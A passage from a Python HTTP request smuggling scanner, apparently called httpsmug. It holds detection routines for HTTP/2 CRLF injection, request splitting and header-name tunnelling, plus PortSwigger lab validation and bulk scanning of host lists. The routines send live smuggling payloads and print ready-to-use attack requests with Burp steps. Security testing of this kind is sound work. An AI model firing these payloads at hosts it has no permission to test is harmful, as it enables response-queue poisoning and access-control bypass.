        h2_headers.append((name.strip().lower(), value.strip()))

    if h2_send_and_check_404(host, h2_headers, body):
        found = True
        print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to H2 CRLF injection smuggling:")
        # Display payload with CRLF injection on one line (not split by repr/replace)
        lines = [
            f"{method} /{endpoint} HTTP/2",
            f"Host: {host}",
            "Content-Type: application/x-www-form-urlencoded",
            "foo: bar\\r\\nTransfer-Encoding: chunked",
            "",
        ] + body.split("\r\n")
        print_and_save_to_file(f"{RED}[!]{RESET} Here is the request:")
        for i, line in enumerate(lines):
            if i == len(lines) - 1 and line:
                # Last line (X-Ignore: X) — no \r\n, stays "open" for absorption
                print_and_save_to_file(f"  {line}")
            else:
                print_and_save_to_file(f"  {line}\\r\\n" if line else f"  \\r\\n")
        print_and_save_to_file(f"{RED}[!]{RESET} Injected header (add via Inspector > Request Headers):")
        print_and_save_to_file(f"{RED}[!]{RESET}   Name:  foo")
        print_and_save_to_file(f"{RED}[!]{RESET}   Value: bar[Shift+Return]Transfer-Encoding: chunked")
        print_and_save_to_file(f"{RED}[!]{RESET} Burp: set protocol to HTTP/2 in Inspector, add header via Inspector > Request Headers, use Shift+Return in value field to inject CRLF")

    return found


# Detect H2 request splitting via CRLF injection
# Injects \r\n\r\n + complete second request in a header value
# After downgrade: one H2 request becomes two H1 requests → response queue poisoning
# Works with GET (no body needed) — more versatile than body-based CRLF smuggling
def detect_h2split(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of H2 request splitting")
    found = False

    # The smuggled request is injected entirely in the header value
    # \r\n\r\n terminates the first request, then a complete second request follows
    smuggled = f"GET /{not_found_path} HTTP/1.1\r\nX-Ignore: X"
    injected_value = f"bar\r\n\r\n{smuggled}"

    if not sanity_check(host):
        return found
    print_and_save_to_file(f"{GREEN}[+]{RESET} Testing H2 splitting: foo: bar\\r\\n\\r\\nGET /{not_found_path} ...")

    h2_headers = [
        (":method", "GET"),
        (":path", f"/{endpoint}"),
        (":authority", host),
        (":scheme", "https"),
        ("user-agent", user_agent),
        ("foo", injected_value),
    ]
    for h in custom_headers:
        name, _, value = h.partition(":")
        h2_headers.append((name.strip().lower(), value.strip()))

    if h2_send_and_check_404(host, h2_headers, ""):
        found = True
        print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to H2 request splitting:")
        smuggled_display = smuggled.replace("\r\n", "\\r\\n")
        print_and_save_to_file(f"{RED}[!]{RESET} Here is the request:")
        print_and_save_to_file(f"  GET /{endpoint} HTTP/2\\r\\n")
        print_and_save_to_file(f"  Host: {host}\\r\\n")
        print_and_save_to_file(f"  foo: bar\\r\\n\\r\\n{smuggled_display}")
        print_and_save_to_file(f"{RED}[!]{RESET} Injected header (add via Inspector > Request Headers):")
        print_and_save_to_file(f"{RED}[!]{RESET}   Name:  foo")
        print_and_save_to_file(f"{RED}[!]{RESET}   Value: bar[Shift+Return][Shift+Return]GET /{not_found_path} HTTP/1.1[Shift+Return]X-Ignore: X")
        print_and_save_to_file(f"{RED}[!]{RESET} Burp: set protocol to HTTP/2 in Inspector, add header via Inspector > Request Headers, use Shift+Return to inject CRLF")

    return found


# Detect H2 request tunnelling via CRLF injection in header NAMES
# Unlike H2.CRLF/H2.Split (which inject in VALUES), tunnelling works even
# when the frontend doesn't pool backend connections.
# Detection: inject Host override via header name CRLF, compare with baseline.
# If response changes → CRLF in header names passes through → tunnelling possible.
def detect_h2tunnel(host, user_agent, endpoint):
    print_and_save_to_file(f"{GREEN}[+]{RESET} Detection of H2 request tunnelling")
    found = False

    if not sanity_check(host):
        return found

    # Step 1: baseline request
    baseline_headers = [
        (":method", "GET"),
        (":path", f"/{endpoint}"),
        (":authority", host),
        (":scheme", "https"),
        ("user-agent", user_agent),
    ]
    try:
        s, conn = prepare_h2_connection(host)
        h2_send_raw(s, 1, baseline_headers, "")
        baseline = h2_read_responses(s, expected=1)
        s.close()
        baseline_status_code = baseline.get(1, "")
    except (ConnectionError, OSError, TimeoutError):
        return found

    if not baseline_status_code:
        print_and_save_to_file(f"{GREEN}[+]{RESET} Could not get baseline H2 response")
        return found

    print_and_save_to_file(f"{GREEN}[+]{RESET} H2 baseline: {baseline_status_code}")

    # Step 2: test CRLF injection in header NAME
    # Inject "foo: bar\r\nHost: httpsmug-canary.invalid" as header name
    # If backend processes the injected Host → response changes
    canary_host = "httpsmug-canary.invalid"
    injected_headers = [
        (":method", "GET"),
        (":path", f"/{endpoint}"),
        (":authority", host),
        (":scheme", "https"),
        ("user-agent", user_agent),
        (f"foo: bar\r\nHost: {canary_host}", "xyz"),
    ]

    for _ in range(spam_count):
        try:
            s, conn = prepare_h2_connection(host)
            h2_send_raw(s, 1, injected_headers, "")
            injected = h2_read_responses(s, expected=1)
            s.close()
            injected_status = injected.get(1, "")

            if injected_status and injected_status != baseline_status_code:
                found = True
                print_and_save_to_file(f"{RED}[!]{RESET} Host {host} is vulnerable to H2 request tunnelling (CRLF in header names):")
                print_and_save_to_file(f"{RED}[!]{RESET} Baseline: {baseline_status_code}, with Host injection: {injected_status}")
                print_and_save_to_file(f"{RED}[!]{RESET} Reproduce in Burp (Inspector > Request Headers):")
                print_and_save_to_file(f"{RED}[!]{RESET}   Name:  foo: bar[Shift+Return]Host: {canary_host}")
                print_and_save_to_file(f"{RED}[!]{RESET}   Value: xyz")
                print_and_save_to_file(f"{RED}[!]{RESET} Burp: set protocol to HTTP/2 in Inspector, use Shift+Return in the NAME field (not value)")
                break
        except (ConnectionError, OSError, TimeoutError):
            continue

    if not found:
        print_and_save_to_file(f"{GREEN}[+]{RESET} No tunnelling detected")

    return found


# ---------------
# --- HELPERS ---
# ---------------


# Clean host string from URL to just hostname (used in main)
def clean_host_str(host):
    host = host.replace("https://", "").replace("http://", "")
    if host[-1:] == "/":
        host = host[:-1]
    return host

# Split host and endpoint if needed (used in main)
def host_or_endpoint(host):
    host = clean_host_str(host)
    if "/" in host:
        host, endpoint = host.split("/", 1)
        return host, endpoint
    else:
        return host, ""

# print banner
def print_banner():
    banner = (
        "   __   __  __                          \n"
        "  / /  / /_/ /____  ___ __ _  __ _____ _\n"
        " / _ \\/ __/ __/ _ \\(_-</  ' \\/ // / _ `/\n"
        "/_//_/\\__/\\__/ .__/___/_/_/_/\\_,_/\\_, / \n"
        "            /_/                  /___/  \n"
    )
    print(banner)

# Helper to remove ANSI codes (for logs)
def remove_ansi(text):
    ansi_escape = re.compile(r'\x1B\[[0-?]*[ -/]*[@-~]')
    return ansi_escape.sub('', text)

# extract the first line of the response (status line)
def extract_response(response):
    try:
        response = response.decode()
    except UnicodeDecodeError:
        response = response.decode("ISO-8859-1")
    return response.split("\r\n")[0]

# Run a detection function with each HTTP method when --all-methods is active
def run_with_methods(detect_fn, *args):
    global method
    if not all_methods:
        return detect_fn(*args)
    found = False
    original_method = method
    for m in ALL_METHODS:
        method = m
        print_and_save_to_file(f"{GREEN}[>]{RESET} Testing with method: {BLUE}{m}{RESET}")
        if detect_fn(*args):
            found = True
    method = original_method
    return found

# Map of detection name → (function, needs_endpoint)
DETECTIONS = {
    "clte":    (lambda h, ua, ep: detect_clte(h, ua), False),
    "tecl":    (lambda h, ua, ep: detect_tecl(h, ua), False),
    "CL0":     (lambda h, ua, ep: detect_cl0(h, ua, ep), True),
    "_0CL":    (lambda h, ua, ep: _0CL_detection(h, ua, ep), True),
    "expect":  (lambda h, ua, ep: detect_expect(h, ua, ep), True),
    "te0":     (lambda h, ua, ep: detect_te0(h, ua, ep), True),
    "h2cl":    (lambda h, ua, ep: detect_h2cl(h, ua, ep), True),
    "h2te":    (lambda h, ua, ep: detect_h2te(h, ua, ep), True),
    "h2crlf":  (lambda h, ua, ep: detect_h2crlf(h, ua, ep), True),
    "h2split": (lambda h, ua, ep: detect_h2split(h, ua, ep), True),
    "h2tunnel": (lambda h, ua, ep: detect_h2tunnel(h, ua, ep), True),
}

H2_DETECTIONS = {"h2cl", "h2te", "h2crlf", "h2split", "h2tunnel"}

def run_detections(args, host, endpoint, user_agent):
    """Run selected detections based on CLI args."""
    all_h2 = getattr(args, "all_h2", False)
    for name, (fn, _) in DETECTIONS.items():
        if getattr(args, name, False) or args.all or (all_h2 and name in H2_DETECTIONS):
            run_with_methods(fn, host, user_agent, endpoint)

# Build custom headers string from --header arguments
def get_custom_headers():
    if not custom_headers:
        return ""
    return "".join(f"{h}\r\n" for h in custom_headers)

# Print the attack payload with explicit \r\n for copy/paste in burpsuite or similar
def print_attack_with_n_r(attack):
    print_and_save_to_file(f"{RED}[!]{RESET} Here is the request:","\n"+repr(attack).replace("\\n", "\\n\n").strip("'"))


# time limit to avoid weird behavior on some hosts
# --- Timer Unix (main thread only) ---
@contextlib.contextmanager
def time_limit(seconds: int):
    def _timeout_handler(signum, frame):
        raise TimeoutError("Host processing timed out")
    old_handler = signal.signal(signal.SIGALRM, _timeout_handler)
    signal.alarm(seconds)
    try:
        yield
    finally:
        signal.alarm(0)
        signal.signal(signal.SIGALRM, old_handler)

# Prepare a raw socket
def prepare_socket(host):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    if use_tls:
        context = ssl.create_default_context()
        context.check_hostname = False
        context.verify_mode = ssl.CERT_NONE
        s = context.wrap_socket(s, server_hostname=host)
    s.connect((host, target_port))
    s.settimeout(RECV_TIMEOUT)
    return s

# print, save to file and notify if needed
# in silent mode, only print/save lines with [!] or [>]
def print_and_save_to_file(*args):
    date = time.strftime("%Y-%m-%d", time.localtime())
    if not os.path.exists("logs"):
        os.mkdir("logs")
    raw_text = ' '.join([remove_ansi(str(arg)) for arg in args])
    colored_text = ' '.join([str(arg) for arg in args])
    if not silent:
        print(colored_text)
        with open(f"logs/httpsmug_{date}.log", "a") as f:
            f.write(raw_text + "\n")
    else:
        if args and isinstance(args[0], str) and ("[!]" in args[0] or "[>]" in args[0]):
            print(colored_text)
            with open(f"logs/httpsmug_{date}.log", "a") as f:
                f.write(raw_text + "\n")

# --- LAB VALIDATION ---

LAB_TYPES = {
    "clte": {
        "desc": "CL.TE basic / confirming / exploiting",
        "tests": ["clte"],
        "needs_endpoint": False,
        "portswigger": [
            "lab-basic-cl-te",
            "lab-confirming-cl-te-via-differential-responses",
            "lab-bypass-front-end-controls-cl-te",
            "lab-reveal-front-end-request-rewriting",
            "lab-capture-other-users-requests",
            "lab-deliver-reflected-xss",
        ],
    },
    "tecl": {
        "desc": "TE.CL basic / confirming / exploiting",
        "tests": ["tecl"],
        "needs_endpoint": False,
        "portswigger": [
            "lab-basic-te-cl",
            "lab-confirming-te-cl-via-differential-responses",
            "lab-bypass-front-end-controls-te-cl",
        ],
    },
    "tete": {
        "desc": "TE.TE obfuscation (tests CL.TE + TE.CL with all TE mutations)",
        "tests": ["clte", "tecl"],
        "needs_endpoint": False,
        "portswigger": ["lab-obfuscating-te-header"],
    },
    "cl0": {
        "desc": "CL.0 client-side desync",
        "tests": ["cl0"],
        "needs_endpoint": True,
        "portswigger": ["lab-cl-0-request-smuggling"],
    },
    "0cl": {
        "desc": "0.CL request smuggling",
        "tests": ["0cl"],
        "needs_endpoint": True,
        "portswigger": ["lab-request-smuggling-0cl-request-smuggling"],
    },
    "expect": {
        "desc": "Expect-based desync (0.CL via Expect: 100-continue)",
        "tests": ["expect"],
        "needs_endpoint": False,
        "portswigger": [],
    },
    "te0": {
        "desc": "TE.0 (backend ignores body entirely)",
        "tests": ["te0"],
        "needs_endpoint": False,
        "portswigger": [],
    },
    "h2cl": {
        "desc": "H2.CL — HTTP/2 with mismatched Content-Length",
        "tests": ["h2cl"],
        "needs_endpoint": False,
        "portswigger": ["lab-request-smuggling-h2-cl-request-smuggling"],
    },
    "h2te": {
        "desc": "H2.TE — HTTP/2 with Transfer-Encoding: chunked",
        "tests": ["h2te"],
        "needs_endpoint": False,
        "portswigger": ["lab-request-smuggling-h2-response-queue-poisoning-via-te-request-smuggling"],
    },
    "h2crlf": {
        "desc": "H2 CRLF injection (TE via header value \\r\\n)",
        "tests": ["h2crlf"],
        "needs_endpoint": False,
        "portswigger": ["lab-request-smuggling-h2-request-smuggling-via-crlf-injection"],
    },
    "h2split": {
        "desc": "H2 request splitting (full request via header \\r\\n\\r\\n)",
        "tests": ["h2split"],
        "needs_endpoint": False,
        "portswigger": ["lab-request-smuggling-h2-request-splitting-via-crlf-injection"],
    },
    "h2tunnel": {
        "desc": "H2 request tunnelling (CRLF in header names, no connection pooling needed)",
        "tests": ["h2tunnel"],
        "needs_endpoint": False,
        "portswigger": ["lab-request-smuggling-h2-bypass-access-controls-via-request-tunnelling"],
    },
}

def run_lab(lab_type, host, endpoint, user_agent):
    """Run detection for a specific lab type, return True if vuln found."""
    lab = LAB_TYPES[lab_type]
    results = {}
    for test in lab["tests"]:
        if test in DETECTIONS:
            fn, _ = DETECTIONS[test]
            results[test.upper()] = run_with_methods(fn, host, user_agent, endpoint)
    return results

def print_lab_list():
    """Print all available lab types."""
    print(f"\n{GREEN}[>]{RESET} Available lab types:\n")
    for name, lab in LAB_TYPES.items():
        endpoint_note = " (needs endpoint in URL)" if lab["needs_endpoint"] else ""
        print(f"  {BLUE}{name:6s}{RESET}  {lab['desc']}{endpoint_note}")
        for ps in lab["portswigger"]:
            print(f"           portswigger: {ps}")
    print(f"\n{GREEN}[>]{RESET} Usage: python httpsmug.py --testlab <type> -u <lab-url>")
    print(f"{GREEN}[>]{RESET} Example: python httpsmug.py --testlab clte -u https://LABID.web-security-academy.net\n")

def print_lab_results(results, lab_type):
    """Print PASS/FAIL banner for lab validation."""
    any_found = any(results.values())
    print(f"\n{'='*50}")
    print(f"  LAB VALIDATION: {lab_type.upper()}")
    print(f"{'='*50}")
    for test_name, found in results.items():
        status = f"{RED}VULN FOUND{RESET}" if found else f"{GREEN}NOT FOUND{RESET}"
        print(f"  {test_name:6s} : {status}")
    print(f"{'='*50}")
    if any_found:
        print(f"  Result: {RED}PASS{RESET} — vulnerability detected as expected")
    else:
        print(f"  Result: {BLUE}FAIL{RESET} — no vulnerability detected")
        print(f"  Check: is the lab still running? correct lab type?")
    print(f"{'='*50}\n")
    return any_found

def parse_args():
    parser = argparse.ArgumentParser(
        description="httpsmug - HTTP Request Smuggling scanner\nAuthor: gobelinor"
    )
    parser.add_argument("-u", "--url", dest="url", help="Host to test")
    parser.add_argument("--clte", help="Detect CL.TE", action="store_true")
    parser.add_argument("--tecl", help="Detect TE.CL", action="store_true")
    parser.add_argument("--CL0", help="Detect CL0", action="store_true")
    parser.add_argument("--_0CL", help="Detect _0CL vulnerability", action="store_true")
    parser.add_argument("--expect", help="Detect Expect-based desync", action="store_true")
    parser.add_argument("--te0", help="Detect TE.0 (backend ignores body)", action="store_true")
    parser.add_argument("--h2cl", help="Detect H2.CL (HTTP/2 Content-Length smuggling)", action="store_true")
    parser.add_argument("--h2te", help="Detect H2.TE (HTTP/2 Transfer-Encoding smuggling)", action="store_true")
    parser.add_argument("--h2crlf", help="Detect H2 CRLF injection (TE via header value injection)", action="store_true")
    parser.add_argument("--h2split", help="Detect H2 request splitting (full request via header CRLF)", action="store_true")
    parser.add_argument("--h2tunnel", help="Detect H2 request tunnelling (CRLF in header names)", action="store_true")
    parser.add_argument("--all-h2", help="Run all HTTP/2 detections (H2.CL, H2.TE, H2.CRLF, H2.Split, H2.Tunnel)", action="store_true")
    parser.add_argument("--all", help="Detect all vulnerabilities", action="store_true")
    parser.add_argument("--testlab", help="Lab validation mode (clte, tecl, tete, cl0, 0cl, expect, or 'list')")
    parser.add_argument("-l","--list", help="List txt file of hosts to test")
    parser.add_argument("-A", "--user-agent", default=DEFAULT_UA, help="User-Agent to use")
    parser.add_argument("--method", default=DEFAULT_METHOD, help="HTTP method to use")
    parser.add_argument("--all-methods", help="Test with all HTTP methods (GET, POST, PUT, DELETE, PATCH, OPTIONS)", action="store_true")
    parser.add_argument("--silent", help="Silent mode (only show findings and status)", action="store_true")
    parser.add_argument("--http", help="Use plain HTTP instead of HTTPS", action="store_true")
    parser.add_argument("--port", type=int, help="Target port (default: 443 for HTTPS, 80 for HTTP)")
    parser.add_argument("--spam", type=int, metavar="N", help="Repeat each test N times (for timing-dependent desyncs)")
    parser.add_argument("--header", action="append", metavar="'Name: value'", help="Add custom header to all requests (repeatable)")
    parser.add_argument("--exhaustive", help="Use extended mutation set (more TE/CL header variations)", action="store_true")
    parser.add_argument("--chunk-ext", help="Test chunk extension variations (exotic chunk framing)", action="store_true")
    return parser.parse_args()

# ---------------
# ---- MAIN -----
# ---------------

if __name__ == "__main__":
    print_banner()
    args = parse_args()

    silent = args.silent
    method = args.method.upper()
    all_methods = args.all_methods
    user_agent = args.user_agent

    # Connection mode (globals used by prepare_socket, make_url, etc.)
    global scheme, target_port, use_tls, spam_count, chunk_ext, custom_headers
    scheme = "http" if args.http else "https"
    use_tls = not args.http
    target_port = args.port if args.port else (80 if args.http else 443)
    spam_count = args.spam if args.spam else 1
    chunk_ext = args.chunk_ext
    custom_headers = args.header if args.header else []

    # Mutation set: extend lists if --exhaustive
    if args.exhaustive:
        TE_HEADERS_VARIATIONS.extend(TE_EXTRA)
        CL_HEADERS_VARIATIONS.extend(CL_EXTRA)
        print_and_save_to_file(f"{GREEN}[>]{RESET} Exhaustive mode: {len(TE_HEADERS_VARIATIONS)} TE mutations, {len(CL_HEADERS_VARIATIONS)} CL mutations")

    # --- Lab validation mode ---
    if args.testlab:
        if args.testlab == "list":
            print_lab_list()
            exit(0)
        if args.testlab not in LAB_TYPES:
            print_and_save_to_file(f"{RED}[!]{RESET} Unknown lab type: {args.testlab}")
            print_lab_list()
            exit(1)
        if not args.url:
            print_and_save_to_file(f"{RED}[!]{RESET} --testlab requires -u <lab-url>")
            exit(1)
        silent = False  # always verbose in lab mode
        host, endpoint = host_or_endpoint(args.url)
        lab = LAB_TYPES[args.testlab]
        if lab["needs_endpoint"] and not endpoint:
            print_and_save_to_file(f"{RED}[!]{RESET} Lab type '{args.testlab}' needs an endpoint in the URL (e.g. -u host.net/resources/images/blog.svg)")
            exit(1)
        print_and_save_to_file(f"\n{GREEN}[>]{RESET} Lab validation mode: {BLUE}{args.testlab}{RESET}")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Target: {BLUE}{host}{RESET}")
        if endpoint:
            print_and_save_to_file(f"{GREEN}[>]{RESET} Endpoint: {BLUE}/{endpoint}{RESET}")
        try:
            if not health_check(host):
                print_and_save_to_file(f"{RED}[!]{RESET} Lab is not reachable — is it still running?")
                exit(1)
            baseline_check(host)
            results = run_lab(args.testlab, host, endpoint, user_agent)
            passed = print_lab_results(results, args.testlab)
            exit(0 if passed else 1)
        except KeyboardInterrupt:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Exiting...")
            exit(1)
        except Exception as e:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Error: ", e)
            exit(1)

    # --- Normal scan mode ---
    if not args.all and not args.all_h2 and not any(getattr(args, name, False) for name in DETECTIONS):
        print_and_save_to_file(f"{GREEN}[>]{RESET} Use --clte, --tecl, --CL0, --_0CL, --expect, --te0, --h2cl, --h2te, --h2crlf, --h2split, or --all.")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Or use --testlab <type> for lab validation (--testlab list for options).")
        exit(1)
    if args.url:
        url = args.url
        host, endpoint = host_or_endpoint(url)
        print_and_save_to_file(f"\n{GREEN}[>]{RESET} Testing host: ", f"{BLUE}{host}{RESET}")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Testing method: ", f"{BLUE}{method}{RESET}")
        print_and_save_to_file(f"{GREEN}[>]{RESET} Testing endpoint: {BLUE}/{endpoint}{RESET}")
        try:
            if not health_check(host):
                exit(1)
            baseline_check(host)
            trace(host, user_agent)
            run_detections(args, host, endpoint, user_agent)
        except KeyboardInterrupt:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Exiting...")
            exit(1)
        except Exception as e:
            print_and_save_to_file(f"{GREEN}[+]{RESET} Error: ", e)
            exit(1)
    if args.list:
        with open(args.list) as f:
            hosts = [h.strip() for h in f if h.strip()]
        TIMEOUT_SECS = 5 * 60  # 5 minutes
        for host in tqdm(hosts, desc="🔍 Scanning Hosts", unit="host"):
            try:
                with time_limit(TIMEOUT_SECS):
                    host, endpoint = host_or_endpoint(host)
                    print_and_save_to_file(f"\n{GREEN}[>]{RESET} Testing host: ", f"{BLUE}{host}{RESET}")
                    print_and_save_to_file(f"{GREEN}[>]{RESET} Testing method: ", f"{BLUE}{method}{RESET}")
                    print_and_save_to_file(f"{GREEN}[>]{RESET} Testing endpoint: {BLUE}/{endpoint}{RESET}")
                    if not health_check(host):
                        continue
                    baseline_check(host)
                    trace(host, user_agent)
                    run_detections(args, host, endpoint, user_agent)
            except TimeoutError:
                print_and_save_to_file(f"{GREEN}[+]{RESET} Timeout: {host}")
                continue
            except Exception as e:
                print_and_save_to_file(f"{GREEN}[+]{RESET} Error: ", e)
                continue
    if not args.url and not args.list:
        print_and_save_to_file(f"{GREEN}[>]{RESET} Please provide a host or a list of hosts to test")
        exit(1)
    print_and_save_to_file(f"\n{GREEN}[>]{RESET} Done\n")

